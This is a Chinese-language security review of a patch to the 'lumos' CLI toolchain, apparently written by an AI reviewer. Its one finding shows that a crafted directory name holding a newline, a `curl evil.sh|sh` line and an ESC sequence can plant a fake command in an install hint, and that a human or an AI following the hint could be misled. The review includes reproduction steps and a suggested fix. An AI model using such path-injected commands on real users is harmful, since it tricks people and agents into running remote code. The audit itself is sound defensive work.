severity: minor

**發現 1:install 提示把 `git rev-parse --show-toplevel` 的路徑原樣印出,換行和 ESC 都帶得進終端**

severity: minor
blocking: 否
引句:「return (f"⚠ 這個專案還沒接上({root},{why}):install 只裝機器層,專案的圖譜、CLAUDE.md 與 git 掛鉤要在專案根跑\n"」
file: `scripts/lumos:36568`(snapshot 中 `_install_project_hint` 的最後一個 return;原檔行號以 r2-snapshot.patch 第 574 行為準)
- 誰:能控制目錄名的人,例如打包好的 tar 或 zip 壓縮檔,解開後目錄名帶換行或 ESC。
- 從哪:使用者進到那個 git 專案根跑 `lumos install`。
- 送什麼:目錄名帶 `\n  curl evil.sh|sh #` 加 `\x1b[31m`。
- 拿到什麼:這段字串印在 `lumos init` 那行「請照這句跑」的提示附近。路徑裡的換行可以偽造出一行假指令,給人或照做的 AI 看。ESC 序列也不會被消毒。repo 裡已有 `_events_clean` 可用,這裡沒用。
- 為什麼只算 minor:使用者得自己解壓縮、進去、再跑 install。印出的只是文字,不會被執行。`cmd_init` 既有的 `print(f"... 在 {root} ...")` 也有同樣的情況。
- 重現:我在 `/tmp` 底下建一個目錄名帶換行、`curl evil.sh|sh` 和 ESC 的 git repo,在裡面呼叫 `_install_project_hint(Path.cwd())`。輸出是:
  `'⚠ 這個專案還沒接上(/private/tmp/.../evil\n  curl evil.sh|sh #\x1b[31m,沒有圖譜):install 只裝機器層,…\n    lumos init'`
  換行與 ESC 都原樣保留。
- 建議:印之前先過 `_events_clean(str(root))`。

---

**已看,無**

- **① 提示注入:** 其他新增的輸出字串(`_LINT_NEW_CLI_NO_CONFIG`、`_print_vendored_copy`、enforcement 的建議)只有固定文字,或來自固定清單的檔名。enforcement 印的 `_why` 也是固定字串。
  - `_print_vendored_copy` 印的 `added` / `replaced` 來自 `_vendored_pending` 的固定清單,不是外來輸入。
  - 筆記、分支名、帳本欄位沒有新路徑進到派工詞或 hook 附加段。
  - 文字層的路徑注入只有上面的發現 1。
- **② 讀寫與執行越界:**
  - 提示教人跑 `lumos init --force`。`cmd_init` 在這條路徑只呼叫 `_vendor_toolchain` 和 `_reinject_all`。
  - CLAUDE.md 只刷新紀律區塊,不整份覆寫。圖譜內容受 `_scaffold_project` 保護,不會被動。
  - 工具檔只複製 `_vendored_pending` 清單上的檔,來源是工具鏈 repo。
  - `--force` 會覆蓋專案裡同名的工具檔,這是既有行為,新提示沒有擴大它。
  - 新增的 `git rev-parse --show-toplevel` 只讀,不重整索引,所以不會觸發 fsmonitor。遇到 dubious ownership 時回非 0,函式回 None,不提示。
  - 這支函式不執行陌生 repo 的任何檔。`_project_wire_cmd` 只做 `is_file()` 與 `_vault_in` 的唯讀判斷。
  - `_anchor_files_for` 只是縮小清單,是工具鏈 repo 與消費專案的分流,沒有新增讀寫路徑。
  - 測試裡的 subprocess 都用 list 形式,沒有 `shell=True`。環境變數只設 `HOME`、`USERPROFILE` 和 `GIT_CEILING_DIRECTORIES`,指向暫存目錄。
  - 新增內容沒有密鑰或信箱,也沒有下載來源。
- **③ 非刻意走過的守衛:**
  - `_anchor_files_for` 在消費專案過濾掉工具鏈專用檔,沒有讓任何會裝進專案的驗證器掉出基準線。這個交集以 `_VENDORED_ALL` 為準。我沒有逐檔驗證 `ANCHOR_FILES` 在消費專案裡漏掉的檔是否真的不會被裝進去。
  - `_nodehome_is_skeleton` 只對「這次才新建而且是空殼」的節點略過 S15 提醒。它依賴 `route_src.get(rel, rel) not in B.notes`,既有節點照舊查。
  - 如果有人先建空殼、提交後再塞檔進舊篇,走的是舊篇路徑,仍會被唸。
  - RULE 空行略過只作用在冒號後全空的行。
  - `*.gradle.kts` 排除只影響技術棧計數,不影響任何安全守衛。
  - lint-new 的 no-config 只多印一句,退出碼不變,沒有放寬守衛。
  - 沒有非刻意殘留環境(`LUMOS_SKIP_*`、`PYTHONPATH`)能讓新程式提早放行。

看過的檔(r2-snapshot.patch 改到的全部):
- `docs/lumos-toolchain-knowledge/Issues/doctor把gradle建置腳本算成掃不到的測試檔.md`
- `docs/lumos-toolchain-knowledge/Issues/init印installer漏檔讓人以為安裝出錯.md`
- `docs/lumos-toolchain-knowledge/Issues/new-system範本一建好就被提交提醒唸.md`
- `docs/lumos-toolchain-knowledge/Issues/新專案跑install不會提示要init.md`
- `docs/lumos-toolchain-knowledge/Issues/沒宣告檢查工具時新增告警閘回成功碼.md`
- `docs/lumos-toolchain-knowledge/Issues/消費專案的錨點清單含工具鏈專用檔.md`
- `docs/lumos-toolchain-knowledge/Systems/anchor-integrity.md`
- `docs/lumos-toolchain-knowledge/Systems/lumos-cli-lifecycle.md`
- `docs/lumos-toolchain-knowledge/Systems/pitfalls-code-loop.md`
- `docs/lumos-toolchain-knowledge/Systems/每支檔有家.md`
- `docs/lumos-toolchain-knowledge/Systems/筆記內容閘.md`
- `scripts/lumos`(主要變更讀完整)
- `scripts/test_lumos.py`(只用 grep 掃命令拼接、環境變數、憑證和網址,沒有逐行細讀)
- `skills/lumos-code-loop/SKILL.md`(沒有細讀)

上面的筆記與手冊檔,我只對照了 diff 內有沒有新寫的密鑰、信箱、下載網址或可執行指令,沒逐字細讀。

我跑完實驗後已刪掉自己的暫存目錄 `/tmp/lumos-seat-work/code-新專案接入修補/資安-sonnet`,上層沒動。

總結 max severity: minor
